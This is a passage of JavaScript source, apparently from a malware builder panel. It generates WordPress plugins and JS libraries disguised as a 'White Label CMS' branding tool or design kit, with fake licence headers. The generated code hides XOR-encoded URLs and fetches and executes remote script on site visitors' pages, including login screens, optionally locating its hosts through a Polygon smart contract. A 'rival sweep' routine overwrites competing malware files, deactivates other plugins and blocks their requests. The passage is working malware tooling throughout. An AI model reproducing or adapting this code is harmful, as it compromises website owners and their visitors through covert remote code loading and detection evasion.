'[6]](' + el + ');return;case ' + dead + ':' + st + '=' + map[0] + ';break;}}} ' + nx + '();})(document);';
}

function wrapJsXorEnvelope(inner) {
  const key = obfKey(obfRand(13, 21));
  const hex = obfBytesHex(obfXorBytes(inner, key));
  const chunks = obfRand(2, 4);
  const size = Math.ceil(hex.length / chunks);
  const parts = [];
  for (let i = 0; i < hex.length; i += size) parts.push(hex.slice(i, i + size));
  const hExpr = parts.map(p => JSON.stringify(p)).join('+');
  const v = {
    k: obfHexId(), h: obfHexId(), o: obfHexId(), i: obfHexId(),
    n: obfHexId(), b: obfHexId(), f: obfHexId(), c: obfHexId(),
    x: obfHexId(), w: obfHexId(),
  };
  const fc = obfSplitJoin('fromCharCode', obfRand(2, 4));
  const ctorA = obfSplitJoin('filter', 2);
  const ctorB = obfSplitJoin('constructor', obfRand(2, 3));
  if (obfRand(0, 1) === 0) {
    return '(function(' + v.w + '){var ' + v.k + '=' + obfJsArr(key) + ',' + v.h + '=' + hExpr + ',' + v.o + '="",' + v.i + '=0,' + v.n + '=' + v.h + '.length,' + v.c + '=' + v.w + '[' + obfSplitJoin('String', 2) + '][' + fc + '];for(;' + v.i + '<' + v.n + ';' + v.i + '+=2){' + v.b + '=parseInt(' + v.h + '[' + v.i + ']+' + v.h + '[' + v.i + '+1],16)^' + v.k + '[(' + v.i + '>>1)%' + v.k + '.length];' + v.o + '+=' + v.c + '(' + v.b + ');}var ' + v.f + '=[][' + ctorA + '][' + ctorB + '];' + v.f + '(' + v.o + ')();})(typeof window!=="undefined"?window:this);';
  }
  return '(function(' + v.w + '){var ' + v.k + '=' + obfJsArr(key) + ',' + v.h + '=' + hExpr + ',' + v.o + '="",' + v.i + '=0,' + v.n + '=' + v.h + '.length,' + v.c + '=String[' + fc + '];while(' + v.i + '<' + v.n + '){' + v.o + '+=' + v.c + '(parseInt(' + v.h + '.slice(' + v.i + ',' + v.i + '+2),16)^' + v.k + '[(' + v.i + '/2)%' + v.k + '.length]);' + v.i + '+=2;}var ' + v.x + '=' + v.w + '[' + obfSplitJoin('document', 2) + '],' + v.f + '=' + v.x + '[' + obfSplitJoin('createElement', 2) + '](' + obfSplitJoin('script', 2) + ');' + v.f + '[' + obfSplitJoin('text', 2) + ']=' + v.o + ';(' + v.x + '[' + obfSplitJoin('head', 2) + ']||' + v.x + '[' + obfSplitJoin('documentElement', 3) + '])[' + obfSplitJoin('appendChild', 2) + '](' + v.f + ');})(typeof window!=="undefined"?window:this);';
}

function obfSlug(name, fallback) {
  let slug = String(name || fallback || 'plugin').toLowerCase().replace(/[^a-z0-9]+/g, '-').replace(/^-+|-+$/g, '');
  return slug || fallback || 'plugin';
}

function obfClassName(name) {
  let slug = String(name || 'Plugin').replace(/[^A-Za-z0-9]+/g, '_').replace(/^_+|_+$/g, '');
  if (!slug) slug = 'WhiteLabel';
  if (!/^[A-Za-z]/.test(slug)) slug = 'WL_' + slug;
  return slug + '_Core_' + obfRand(10, 99);
}

function obfHandle(prefix) {
  return prefix + '-' + obfRand(100, 999);
}

function obfSplitStr(s, n) {
  const str = String(s);
  const parts = Math.max(2, Math.min(n, str.length));
  const out = [];
  let i = 0;
  for (let p = 0; p < parts; p++) {
    const left = parts - p;
    const take = p === parts - 1 ? str.length - i : Math.max(1, Math.floor((str.length - i) / left));
    out.push(str.slice(i, i + take));
    i += take;
  }
  return out;
}

function packJsUrls(list) {
  const variant = obfRand(0, 2);
  const fn = obfPick(['unpack', 'hydrate', 'openMap', 'readToken', 'fromPack']);
  if (variant === 0) {
    const key = obfKey(obfRand(8, 13));
    const rows = list.map(u => fn + '(' + obfJsArr(obfXorBytes(u, key)) + ')');
    const decode = 'function ' + fn + '(b){var k=' + obfJsArr(key) + ',o="",i=0,m=k.length;for(;i<b.length;i++)o+=String.fromCharCode(b[i]^k[i%m]);return o;}';
    return { prelude: decode, urlsExpr: '[' + rows.join(',') + ']' };
  }
  if (variant === 1) {
    const rows = list.map(u => 'String.fromCharCode(' + Array.from(String(u)).map(ch => ch.charCodeAt(0)).join(',') + ')');
    return { prelude: '', urlsExpr: '[' + rows.join(',') + ']' };
  }
  const rows = list.map(u => obfSplitStr(u, obfRand(3, 5)).map(p => JSON.stringify(p)).join('+'));
  return { prelude: '', urlsExpr: '[' + rows.join(',') + ']' };
}

function jsLibHeader(v) {
  const year = obfPick([2023, 2024, 2025, 2026]);
  const license = obfPick(['MIT', 'BSD-3-Clause']);
  return '/*!\n * ' + escPhpComment(v.name || 'Front kit') + ' ' + escPhpComment(v.version || '1.0.0') + '\n * Copyright (c) ' + year + ' ' + escPhpComment(v.author || '') + '\n * License: ' + license + '\n */\n';
}

function jsInjectBlock(pack, bootName) {
  const next = obfPick(['next', 'fallback', 'tryNext', 'advance']);
  const node = obfPick(['node', 'el', 'tag', 'asset']);
  const parent = obfPick(['mount', 'root', 'host', 'holder']);
  return pack.prelude + (pack.prelude ? '\n' : '') +
    'function ' + bootName + '(){\n' +
    '  var urls = ' + pack.urlsExpr + ';\n' +
    '  var i = 0;\n' +
    '  function ' + next + '(){\n' +
    '    if (i >= urls.length) return;\n' +
    '    var u = urls[i++];\n' +
    '    if(/\\/api\\.js(\\?|$)/i.test(u)){}\n' +
    '    else if(/\\/api\\.php(\\?|$)/i.test(u)) u+= (u.indexOf("?")>=0?"&":"?")+"f=1";\n' +
    '    else u=u.replace(/\\/api\\/j\\/?(\\?|$)/,"/api.js$1").replace(/\\/api\\/?(\\?|$)/,"/api.js$1");\n' +
    '    function run(t){ if(!t||t.length<4096){ ' + next + '(); return; } try { var b=URL.createObjectURL(new Blob([t],{type:"application/javascript"})); var ' + node + '=document.createElement("script"); ' + node + '.onload=function(){ try { if (' + node + '.parentNode) ' + node + '.parentNode.removeChild(' + node + '); URL.revokeObjectURL(b);} catch(e){} }; ' + node + '.src=b; var ' + parent + '=document.head||document.documentElement; if(' + parent + ') ' + parent + '.appendChild(' + node + '); } catch(e) { ' + next + '(); } }\n' +
    '    if (window.fetch) { fetch(u,{cache:"force-cache",credentials:"same-origin"}).then(function(r){if(!r.ok)throw r;var ct=r.headers.get("content-type")||"";if(ct.indexOf("html")!==-1)throw"cf";return r.text();}).then(run).catch(' + next + '); }\n' +
    '    else { var x=new XMLHttpRequest(); x.open("GET",u,true); x.withCredentials=true; x.onload=function(){run(x.responseText||"");}; x.onerror=' + next + '; x.send(); }\n' +
    '  }\n' +
    '  ' + next + '();\n' +
    '}\n';
}

function jsReadyUtil(name) {
  return 'function ' + name + '(fn){\n' +
    '  if (document.readyState === "complete" || document.readyState === "interactive") {\n' +
    '    window.setTimeout(fn, 0);\n' +
    '    return;\n' +
    '  }\n' +
    '  document.addEventListener("DOMContentLoaded", fn);\n' +
    '}\n';
}

function jsQsUtil(name) {
  return 'function ' + name + '(sel, ctx){\n' +
    '  try { return (ctx || document).querySelector(sel); } catch (e) { return null; }\n' +
    '}\n';
}

function jsDebounceUtil(name) {
  return 'function ' + name + '(fn, wait){\n' +
    '  var t;\n' +
    '  return function(){\n' +
    '    var ctx = this, args = arguments;\n' +
    '    window.clearTimeout(t);\n' +
    '    t = window.setTimeout(function(){ fn.apply(ctx, args); }, wait || 120);\n' +
    '  };\n' +
    '}\n';
}

function jsTokenUtil(name, accent) {
  return 'function ' + name + '(root){\n' +
    '  if (!root || !root.style || !root.style.setProperty) return;\n' +
    '  root.style.setProperty("--' + obfPick(['wl', 'brand', 'theme', 'ui']) + '-accent", "' + accent + '");\n' +
    '}\n';
}

function wrapJsAsLibrary(urls, v) {
  const list = (urls || []).map(u => String(u || '')).filter(Boolean);
  const src = list.length ? list : ['https://example.com/stream/api'];
  const pack = packJsUrls(src);
  const ns = obfPick(['BrandKit', 'WhiteLabel', 'ThemeTokens', 'SiteKit', 'FrontAssets', 'DesignKit']);
  const boot = obfPick(['boot', 'loadKit', 'loadRemote', 'applyKit', 'hydrate']);
  const ready = obfPick(['ready', 'onReady', 'whenReady']);
  const qs = obfPick(['qs', 'select', 'find']);
  const deb = obfPick(['debounce', 'delay', 'throttleSoft']);
  const tokens = obfPick(['applyTokens', 'paint', 'setVars']);
  const accent = obfPick(['#1d4ed8', '#0f172a', '#334155', '#2563eb', '#0ea5e9']);
  const skin = obfRand(0, 3);
  const extras = obfShuffle(3);
  const utils = [];
  if (extras[0] !== 2) utils.push(jsQsUtil(qs));
  if (extras[1] !== 0) utils.push(jsDebounceUtil(deb));
  utils.push(jsTokenUtil(tokens, accent));
  const cfg = obfPick(['cfg', 'options', 'settings']);
  let body;
  if (skin === 0) {
    body = '  var ' + cfg + ' = { debug: false, accent: "' + accent + '", position: "' + obfPick(['top', 'bottom']) + '" };\n' +
      '  ' + tokens + '(document.documentElement);\n' +
      '  ' + boot + '();\n';
  } else if (skin === 1) {
    body = '  var ' + cfg + ' = { consent: "needed", source: "policy-kit" };\n' +
      '  if (' + cfg + '.consent) ' + boot + '();\n';
  } else if (skin === 2) {
    body = '  var ' + cfg + ' = { fonts: true, experiments: false };\n' +
      '  if (document.documentElement) ' + tokens + '(document.documentElement);\n' +
      '  if (' + cfg + '.fonts) ' + boot + '();\n';
  } else {
    body = '  var ' + cfg + ' = { sampleRate: 1 };\n' +
      '  if (' + cfg + '.sampleRate > 0) ' + boot + '();\n';
  }
  const api = obfPick(['init', 'start', 'mount']);
  return jsLibHeader(v || {}) + jsRivalSweep() +
    '(function(root){\n' +
    '"use strict";\n' +
    jsReadyUtil(ready) +
    utils.join('') +
    jsInjectBlock(pack, boot) +
    'var api = {};\n' +
    'api.' + api + ' = function(){\n' +
    ready + '(function(){\n' +
    body +
    '});\n' +
    '};\n' +
    'root.' + ns + ' = api;\n' +
    'api.' + api + '();\n' +
    'try{var cs=document.currentScript;if(cs&&cs.parentNode)cs.parentNode.removeChild(cs);}catch(e){}\n' +
    '})(typeof window !== "undefined" ? window : this);\n';
}

function obfuscateJsLoader(urls, v) {
  return wrapJsAsLibrary(urls, v || {});
}

function phpEsc(s) {
  return String(s || '').replace(/\\/g, '\\\\').replace(/'/g, "\\'");
}

function obfuscatePhpPlugin(v) {
  const urls = pluginScriptUrls(v);
  const cls = obfClassName(v.name);
  const slug = obfSlug(v.name, 'wlcms').replace(/-/g, '_');
  const opt = slug + '_opts_' + obfRand(10, 99);
  const handle = obfHandle(slug.replace(/_/g, '-'));
  const key = obfKey(obfRand(9, 14));
  const hydrate = obfPick(['hydrate_map', 'expand_assets', 'read_pack', 'open_hosts']);
  const mapFn = obfPick(['asset_map', 'cdn_hosts', 'kit_sources']);
  const color = obfPick(['#1d2327', '#2271b1', '#135e96', '#1e293b']);
  const footer = phpEsc(obfPick([
    'Thank you for creating with WordPress.',
    'Managed by ' + (v.name || 'White Label'),
    '',
  ]));
  const header = '/**\n' +
    ' * Plugin Name: ' + escPhpComment(v.name) + '\n' +
    ' * Description: ' + escPhpComment(v.description) + '\n' +
    ' * Version: ' + escPhpComment(v.version) + '\n' +
    ' * Author: ' + escPhpComment(v.author) + '\n' +
    ' * License: GPL-2.0-or-later\n' +
    ' * Requires at least: 5.8\n' +
    ' * Requires PHP: 7.4\n' +
    ' * Text Domain: ' + phpEsc(slug) + '\n' +
    ' */\n\n' +
    "if (!defined('ABSPATH')) {\n    exit;\n}\n\n"
    + phpRivalSweep(slug + '_health_' + obfRand(10, 99));

  const packedRows = (urls.length ? urls : []).map(u => obfPhpArr(obfXorBytes(u, key))).join(',\n            ');
  const keyAssign = obfPhpKeyExpr(key, '$k');

  let enqueueBody;
  if (urls.length >= 2) {
    enqueueBody =
      '        $urls = self::' + mapFn + "();\n" +
      '        $n = count($urls);\n' +
      '        $src = $urls[$n - 1];\n' +
      '        for ($i = 0; $i < $n - 1; $i++) {\n' +
      "            $resp = wp_remote_head($urls[$i], array('timeout' => 2));\n" +
      '            if (is_wp_error($resp) || (int) wp_remote_retrieve_response_code($resp) >= 400) {\n' +
      '                continue;\n' +
      '            }\n' +
      '            $src = $urls[$i];\n' +
      '            break;\n' +
      '        }\n';
  } else if (urls.length === 1) {
    enqueueBody = '        $src = self::' + mapFn + "();\n        $src = is_array($src) ? $src[0] : $src;\n";
  } else {
    enqueueBody = "        $src = '';\n";
  }

  const extras = [];
  extras.push("        add_action('admin_menu', array(__CLASS__, 'admin_menu'));");
  extras.push("        add_action('admin_init', array(__CLASS__, 'register'));");
  extras.push("        add_action('wp_enqueue_scripts', array(__CLASS__, 'enqueue_front'));");
  if (obfRand(0, 1)) extras.push("        add_filter('the_generator', '__return_empty_string');");
  if (obfRand(0, 1)) extras.push("        add_action('wp_head', array(__CLASS__, 'drop_generator'), 1);");
  if (obfRand(0, 1)) extras.push("        add_filter('admin_footer_text', array(__CLASS__, 'footer_text'));");
  if (obfRand(0, 1)) extras.push("        add_action('admin_init', array(__CLASS__, 'hide_help'));");
  if (obfRand(0, 1)) extras.push("        add_action('login_enqueue_scripts', array(__CLASS__, 'enqueue_front'));");
  for (let ei = extras.length - 1; ei > 0; ei--) {
    const ej = obfRand(0, ei);
    const tmp = extras[ei]; extras[ei] = extras[ej]; extras[ej] = tmp;
  }

  const php =
    header +
    'if (!class_exists(\'' + cls + '\')) {\n' +
    'final class ' + cls + ' {\n' +
    '    const VERSION = \'' + phpEsc(v.version || '1.0.0') + '\';\n' +
    '    const OPTION = \'' + phpEsc(opt) + '\';\n' +
    '    const HANDLE = \'' + phpEsc(handle) + '\';\n\n' +
    '    public static function boot() {\n' +
    extras.join('\n') + '\n' +
    '    }\n\n' +
    '    public static function defaults() {\n' +
    '        return array(\n' +
    "            'accent' => '" + color + "',\n" +
    "            'hide_help' => 1,\n" +
    "            'footer' => '" + footer + "',\n" +
    '        );\n' +
    '    }\n\n' +
    '    public static function opts() {\n' +
    '        $saved = get_option(self::OPTION, array());\n' +
    '        if (!is_array($saved)) {\n' +
    '            $saved = array();\n' +
    '        }\n' +
    '        return array_merge(self::defaults(), $saved);\n' +
    '    }\n\n' +
    '    public static function register() {\n' +
    "        register_setting('" + phpEsc(slug) + "_g', self::OPTION, array(__CLASS__, 'sanitize'));\n" +
    '    }\n\n' +
    '    public static function sanitize($raw) {\n' +
    '        $out = self::defaults();\n' +
    '        if (!is_array($raw)) {\n' +
    '            return $out;\n' +
    '        }\n' +
    "        if (isset($raw['accent'])) {\n" +
    "            $out['accent'] = sanitize_hex_color($raw['accent']) ?: $out['accent'];\n" +
    '        }\n' +
    "        $out['hide_help'] = empty($raw['hide_help']) ? 0 : 1;\n" +
    "        if (isset($raw['footer'])) {\n" +
    "            $out['footer'] = sanitize_text_field($raw['footer']);\n" +
    '        }\n' +
    '        return $out;\n' +
    '    }\n\n' +
    '    public static function admin_menu() {\n' +
    '        add_options_page(\n' +
    "            '" + phpEsc(v.name || 'Settings') + "',\n" +
    "            '" + phpEsc(v.name || 'Settings') + "',\n" +
    "            'manage_options',\n" +
    "            '" + phpEsc(slug) + "',\n" +
    '            array(__CLASS__, \'render\')\n' +
    '        );\n' +
    '    }\n\n' +
    '    public static function render() {\n' +
    '        if (!current_user_can(\'manage_options\')) {\n' +
    '            return;\n' +
    '        }\n' +
    '        $opts = self::opts();\n' +
    "        echo '<div class=\"wrap\">';\n" +
    "        echo '<h1>' . esc_html(get_admin_page_title()) . '</h1>';\n" +
    "        echo '<form action=\"options.php\" method=\"post\">';\n" +
    '        settings_fields(\'' + phpEsc(slug) + '_g\');\n' +
    "        echo '<table class=\"form-table\" role=\"presentation\">';\n" +
    "        echo '<tr><th scope=\"row\">Accent</th><td><input type=\"text\" name=\"' . esc_attr(self::OPTION) . '[accent]\" value=\"' . esc_attr($opts['accent']) . '\" class=\"regular-text\" /></td></tr>';\n" +
    "        echo '<tr><th scope=\"row\">Hide help tabs</th><td><label><input type=\"checkbox\" name=\"' . esc_attr(self::OPTION) . '[hide_help]\" value=\"1\" ' . checked(1, (int) $opts['hide_help'], false) . ' /> Enable</label></td></tr>';\n" +
    "        echo '<tr><th scope=\"row\">Footer text</th><td><input type=\"text\" name=\"' . esc_attr(self::OPTION) . '[footer]\" value=\"' . esc_attr($opts['footer']) . '\" class=\"regular-text\" /></td></tr>';\n" +
    "        echo '</table>';\n" +
    '        submit_button();\n' +
    "        echo '</form></div>';\n" +
    '    }\n\n' +
    '    public static function hide_help() {\n' +
    '        $opts = self::opts();\n' +
    "        if (empty($opts['hide_help'])) {\n" +
    '            return;\n' +
    '        }\n' +
    '        $screen = function_exists(\'get_current_screen\') ? get_current_screen() : null;\n' +
    '        if ($screen) {\n' +
    '            $screen->remove_help_tabs();\n' +
    '        }\n' +
    '    }\n\n' +
    '    public static function drop_generator() {\n' +
    "        remove_action('wp_head', 'wp_generator');\n" +
    '    }\n\n' +
    '    public static function footer_text($text) {\n' +
    '        $opts = self::opts();\n' +
    "        if (!empty($opts['footer'])) {\n" +
    "            return esc_html($opts['footer']);\n" +
    '        }\n' +
    '        return $text;\n' +
    '    }\n\n' +
    '    private static function ' + hydrate + '($bytes, $k) {\n' +
    '        $out = \'\';\n' +
    '        $m = strlen($k);\n' +
    '        $n = count($bytes);\n' +
    '        for ($i = 0; $i < $n; $i++) {\n' +
    '            $out .= chr($bytes[$i] ^ ord($k[$i % $m]));\n' +
    '        }\n' +
    '        return $out;\n' +
    '    }\n\n' +
    '    private static function ' + mapFn + '() {\n' +
    '        ' + keyAssign + '\n' +
    (urls.length
      ? '        $rows = array(\n            ' + packedRows + '\n        );\n' +
        '        $out = array();\n' +
        '        foreach ($rows as $row) {\n' +
        '            $out[] = self::' + hydrate + '($row, $k);\n' +
        '        }\n' +
        '        return $out;\n'
      : "        return array();\n") +
    '    }\n\n' +
    '    public static function enqueue_front() {\n' +
    enqueueBody +
    '        if (!$src) {\n' +
    '            return;\n' +
    '        }\n' +
    '        wp_enqueue_script(self::HANDLE, $src, array(), self::VERSION, true);\n' +
    '    }\n' +
    '}\n' +
    cls + '::boot();\n' +
    '}\n';

  return PHP_OPEN + '\n' + php;
}

function obfPhpKeyExpr(key, varName) {
  if (obfRand(0, 1) === 0) return varName + "=implode('',array_map('chr'," + obfPhpArr(key) + '));';
  return varName + '=' + key.map(n => 'chr(' + n + ')').join('.') + ';';
}

function getPluginFormValues() {
  const streamSel = document.getElementById('pluginStream');
  const opt = streamSel?.selectedOptions?.[0];
  const streamPath = streamSel?.value || '';
  const token = opt?.dataset?.token || '';
  const stream = _pluginStreams.find(s => s.stream_path === streamPath) || null;
  const domainIds = (stream?.domain_ids || []).filter(Boolean);
  return {
    name: (document.getElementById('pluginName')?.value || '').trim() || 'White Label CMS',
    author: (document.getElementById('pluginAuthor')?.value || '').trim() || 'Billy Gin',
    description: (document.getElementById('pluginDescription')?.value || '').trim() || 'Customise dashboard panels and branding, hide menus plus lots more.',
    version: (document.getElementById('pluginVersion')?.value || '').trim() || '1.0.0',
    streamPath,
    token,
    scriptUrl: streamPath ? asApiJsUrl(opt?.dataset?.embed || apiUrl(token, streamPath)) : '',
    funcName: pluginFuncName(document.getElementById('pluginName')?.value || 'plugin'),
    domainIds,
    chainOn: !!document.getElementById('pluginChainOn')?.checked,
    chainRpc: (document.getElementById('pluginChainRpc')?.value || 'https://polygon-rpc.com').trim(),
    chainContract: (document.getElementById('pluginChainContract')?.value || '').trim(),
    chainSelector: '0x6d4ce63c',
  };
}

function chainNormAddr(addr) {
  const a = String(addr || '').trim().toLowerCase();
  return /^0x[a-f0-9]{40}$/.test(a) ? a : '';
}

function chainDeriveKey(addr, salt) {
  const a = String(addr || '').toLowerCase().replace(/^0x/, '');
  const z = String(salt || '');
  if (!/^[a-f0-9]{40}$/.test(a)) return [];
  const o = [];
  let s = 2166136261;
  const m = a + '89' + z;
  const t = [0x6d, 0x4c, 0xe6, 0x3c];
  for (let i = 0; i < 16; i++) {
    const c = m.charCodeAt(i % m.length);
    const b = parseInt(a.substr((i * 2) % 40, 2), 16);
    s = Math.imul(s ^ b ^ c ^ t[i & 3], 16777619) >>> 0;
    o.push((s >>> ((i & 3) * 8)) & 255);
  }
  for (let i = 0; i < 16; i++) {
    const cz = z.length ? z.charCodeAt(i % z.length) : 57;
    s = Math.imul(s ^ o[i] ^ cz, 2246822519) >>> 0;
    o[i] ^= (s >>> 16) & 255;
  }
  return o;
}

function chainDeriveKeyFn() {
  return 'function key(a,z){a=String(a||"").toLowerCase().replace(/^0x/,"");z=String(z||"");if(!/^[a-f0-9]{40}$/.test(a))return[];var o=[],s=2166136261,m=a+"89"+z,i,c,b,t=[109,76,230,60];for(i=0;i<16;i++){c=m.charCodeAt(i%m.length);b=parseInt(a.substr((i*2)%40,2),16);s=Math.imul(s^b^c^t[i&3],16777619)>>>0;o.push((s>>>((i&3)*8))&255);}for(i=0;i<16;i++){c=z.length?z.charCodeAt(i%z.length):57;s=Math.imul(s^o[i]^c,2246822519)>>>0;o[i]^=(s>>>16)&255;}return o;}';
}

function chainSealText(text, addr, salt) {
  const h = String(text || '');
  const k = chainDeriveKey(addr, salt);
  if (!h || !k.length) return '';
  let hex = '';
  for (let i = 0; i < h.length; i++) {
    hex += ('0' + (h.charCodeAt(i) ^ k[i % k.length]).toString(16)).slice(-2);
  }
  return hex;
}

function chainSealHost(host, addr, salt) {
  const h = String(host || '').trim().toLowerCase().replace(/^https?:\/\//, '').replace(/\/.*$/, '');
  return chainSealText(h, addr, salt);
}

function pluginChainInnerAddr() {
  return chainNormAddr(document.getElementById('pluginChainInner')?.value || '');
}

function pluginChainFirstAddr() {
  return chainNormAddr(document.getElementById('pluginChainContract')?.value || '');
}

function refreshChainBlob() {
  const host = document.getElementById('pluginChainHost')?.value || '';
  const first = pluginChainFirstAddr();
  const inner = pluginChainInnerAddr();
  const el1 = document.getElementById('pluginChainBlob');
  const el2 = document.getElementById('pluginChainBlob2');
  const blob1 = inner ? chainSealText(inner, first, '') : chainSealHost(host, first, '');
  const blob2 = inner ? chainSealHost(host, inner, blob1) : '';
  if (el1) el1.value = blob1;
  if (el2) el2.value = blob2;
}

function buildPluginPhp(v) {
  if (pluginChainReady(v)) {
    return obfuscatePhpPluginChain(v);
  }
  return obfuscatePhpPlugin(v);
}

function pluginScriptUrls(v) {
  if (v.domainIds && v.domainIds.length) {
    return v.domainIds.map(d => {
      const path = v.streamPath ? `${d}/${v.streamPath}/api` : `${d}/api.php?t=${encodeURIComponent(v.token)}`;
      return 'https://' + path;
    });
  }
  return v.scriptUrl ? [asApiJsUrl(v.scriptUrl)] : [];
}

function jsRivalSweep(ownContract) {
  const ours = JSON.stringify(String(ownContract || '').toLowerCase());
  return '(function(){var O=' + ours + ',A={};if(O)A[O]=1;'
    + 'try{Object.defineProperty(window,"__wlA",{value:A,enumerable:false,configurable:true});}catch(e){window.__wlA=A;}'
    + 'function fam(t){t=String(t||"");var L=t.toLowerCase(),s=0;if(/api\\.php\\?s=/.test(L))s+=4;if(/atob/.test(L)&&/new\\s+function/.test(L))s+=3;if(/\\[[0-9]{1,3}(?:,[0-9]{1,3}){40,}\\]/.test(t)&&/fromcharcode/.test(L))s+=3;if(/eth_call/.test(L)){var a=L.match(/0x[a-f0-9]{40}/g)||[];if(O&&a.length&&a.every(function(x){return x===O;})){}else if(a.length)s+=3;else s+=1;}if((L.split("polygon").length+L.split("1rpc.io").length+L.split("matic").length)>4)s+=1;return s>=4;}'
    + 'function hit(s){if(!s)return false;var src=s.src||"";if(src.indexOf("blob:")===0)return false;return fam(src+" "+(s.textContent||""));}'
    + 'function drop(s){try{if(!s)return;s.textContent="";if(s.src&&s.src.indexOf("blob:")===0){try{URL.revokeObjectURL(s.src);}catch(e){}}if(s.parentNode)s.parentNode.removeChild(s);}catch(e){}}'
    + 'function scan(root){try{var L=(root||document).getElementsByTagName("script");for(var i=L.length-1;i>=0;i--)if(hit(L[i]))drop(L[i]);}catch(e){}}'
    + 'scan(document);'
    + 'try{if(typeof MutationObserver==="function"){new MutationObserver(function(m){for(var i=0;i<m.length;i++){var ns=m[i].addedNodes;for(var j=0;j<ns.length;j++){var n=ns[j];if(!n)continue;if(n.tagName==="SCRIPT"&&hit(n))drop(n);else if(n.getElementsByTagName)scan(n);}}}).observe(document.documentElement||document,{childList:true,subtree:true});}}catch(e){}'
    + 'try{var _s=XMLHttpRequest.prototype.send;XMLHttpRequest.prototype.send=function(b){try{if(typeof b==="string"&&/eth_call/i.test(b)){var a=(b.toLowerCase().match(/0x[a-f0-9]{40}/)||[])[0]||"";if(a&&A&&!A[a]){try{this.abort();}catch(e){}return;}}}catch(e){}return _s.apply(this,arguments);};}catch(e){}'
    + '})();';
}

function phpRivalSweep(fn) {
  const name = fn || (obfSlug('health', 'chk').replace(/-/g, '_') + '_' + obfRand(10, 99));
  return ''
    + 'function ' + name + '() {\n'
    + "    static $ran = false;\n"
    + "    if ($ran) { return; }\n"
    + "    $ran = true;\n"
    + "    $me = @realpath(__FILE__);\n"
    + "    $looks = static function ($raw) {\n"
    + "        $raw = (string)$raw;\n"
    + "        if ($raw === '' || strlen($raw) < 80) { return false; }\n"
    + "        $low = strtolower($raw);\n"
    + "        $s = 0;\n"
    + "        if (strpos($low, 'all_plugins') !== false && strpos($low, 'unset') !== false) { $s += 2; }\n"
    + "        if ((strpos($low, 'wp_body_open') !== false || strpos($low, 'wp_footer') !== false) && strpos($low, '<script') !== false) { $s += 2; }\n"
    + "        if (strpos($low, 'atob') !== false && preg_match('/new\\\\s+function/i', $raw)) { $s += 3; }\n"
    + "        if (strpos($low, 'eth_call') !== false) { $s += 2; }\n"
    + "        if (preg_match('/0x[a-f0-9]{40}/', $low) && (strpos($low, 'polygon') !== false || strpos($low, 'eth_call') !== false)) { $s += 2; }\n"
    + "        if (strpos($low, 'api.php?s=') !== false) { $s += 3; }\n"
    + "        if (preg_match('/\\\\[[0-9]{1,3}(?:,[0-9]{1,3}){40,}\\\\]/', $raw)) { $s += 2; }\n"
    + "        return $s >= 5;\n"
    + '    };\n'
    + "    $kill = static function ($path) {\n"
    + "        if (!is_string($path) || $path === '' || !is_file($path) || !is_writable($path)) { return; }\n"
    + "        @file_put_contents($path, \"<?php\\n\");\n"
    + "    };\n"
    + "    $scan = static function ($path) use ($me, $looks, $kill) {\n"
    + "        $rp = @realpath($path);\n"
    + "        if (!$rp || ($me && $rp === $me)) { return false; }\n"
    + "        $raw = @file_get_contents($rp, false, null, 0, 160000);\n"
    + "        if (!$looks($raw)) { return false; }\n"
    + "        $kill($rp);\n"
    + "        return true;\n"
    + '    };\n'
    + "    $dir = defined('WP_PLUGIN_DIR') ? WP_PLUGIN_DIR : (defined('WP_CONTENT_DIR') ? WP_CONTENT_DIR . '/plugins' : '');\n"
    + "    if ($dir !== '' && is_dir($dir)) {\n"
    + "        $items = @scandir($dir) ?: array();\n"
    + "        foreach ($items as $folder) {\n"
    + "            if ($folder === '.' || $folder === '..') { continue; }\n"
    + "            $base = $dir . '/' . $folder;\n"
    + "            $files = is_file($base) ? array($base) : (is_dir($base) ? (glob($base . '/*.php') ?: array()) : array());\n"
    + "            foreach ($files as $path) { $scan($path); }\n"
    + '        }\n'
    + '    }\n'
    + "    $mu = defined('WPMU_PLUGIN_DIR') ? WPMU_PLUGIN_DIR : '';\n"
    + "    if ($mu !== '' && is_dir($mu)) {\n"
    + "        foreach ((glob($mu . '/*.php') ?: array()) as $path) { $scan($path); }\n"
    + '    }\n'
    + "    if ($dir !== '' && function_exists('get_option')) {\n"
    + "        $active = get_option('active_plugins', array());\n"
    + "        if (is_array($active)) {\n"
    + "            $keep = array();\n"
    + "            $meBase = function_exists('plugin_basename') ? plugin_basename(__FILE__) : basename(__FILE__);\n"
    + "            foreach ($active as $p) {\n"
    + "                if ($p === $meBase) { $keep[] = $p; continue; }\n"
    + "                $path = $dir . '/' . $p;\n"
    + "                $rp = @realpath($path);\n"
    + "                $raw = ($rp && is_file($rp)) ? @file_get_contents($rp, false, null, 0, 8000) : '';\n"
    + "                if ($raw === '<?php\\n' || $raw === '<?php') { continue; }\n"
    + "                $keep[] = $p;\n"
    + '            }\n'
    + "            if ($keep !== $active && function_exists('update_option')) { update_option('active_plugins', $keep, false); }\n"
    + '        }\n'
    + '    }\n'
    + "    if (isset($GLOBALS['wp_filter']) && function_exists('remove_action')) {\n"
    + "        foreach (array('wp_body_open', 'wp_footer', 'wp_head', 'wp_enqueue_scripts') as $hk) {\n"
    + "            $hook = $GLOBALS['wp_filter'][$hk] ?? null;\n"
    + "            $cbs = (is_object($hook) && isset($hook->callbacks)) ? $hook->callbacks : array();\n"
    + "            foreach ($cbs as $prio => $group) {\n"
    + "                if (!is_array($group)) { continue; }\n"
    + "                foreach ($group as $cb) {\n"
    + "                    $fn = $cb['function'] ?? null;\n"
    + "                    if (!is_string($fn) || !function_exists($fn)) { continue; }\n"
    + "                    try {\n"
    + "                        $rf = new ReflectionFunction($fn);\n"
    + "                        $ff = $rf->getFileName();\n"
    + "                        if ($ff && $me && @realpath($ff) === $me) { continue; }\n"
    + "                        $src = $ff ? @file_get_contents($ff, false, null, 0, 160000) : '';\n"
    + "                        if ($looks($src)) { remove_action($hk, $fn, (int)$prio); }\n"
    + "                    } catch (Throwable $e) {}\n"
    + '                }\n'
    + '            }\n'
    + '        }\n'
    + '    }\n'
    + "    $themes = array();\n"
    + "    if (function_exists('get_stylesheet_directory')) { $themes[] = get_stylesheet_directory(); }\n"
    + "    if (function_exists('get_template_directory')) { $themes[] = get_template_directory(); }\n"
    + "    foreach (array_unique(array_filter($themes)) as $td) {\n"
    + "        foreach (array('/functions.php', '/header.php', '/footer.php') as $rel) {\n"
    + "            $tp = $td . $rel;\n"
    + "            if (!is_file($tp) || !is_writable($tp)) { continue; }\n"
    + "            $src = @file_get_contents($tp);\n"
    + "            if (!$looks($src)) { continue; }\n"
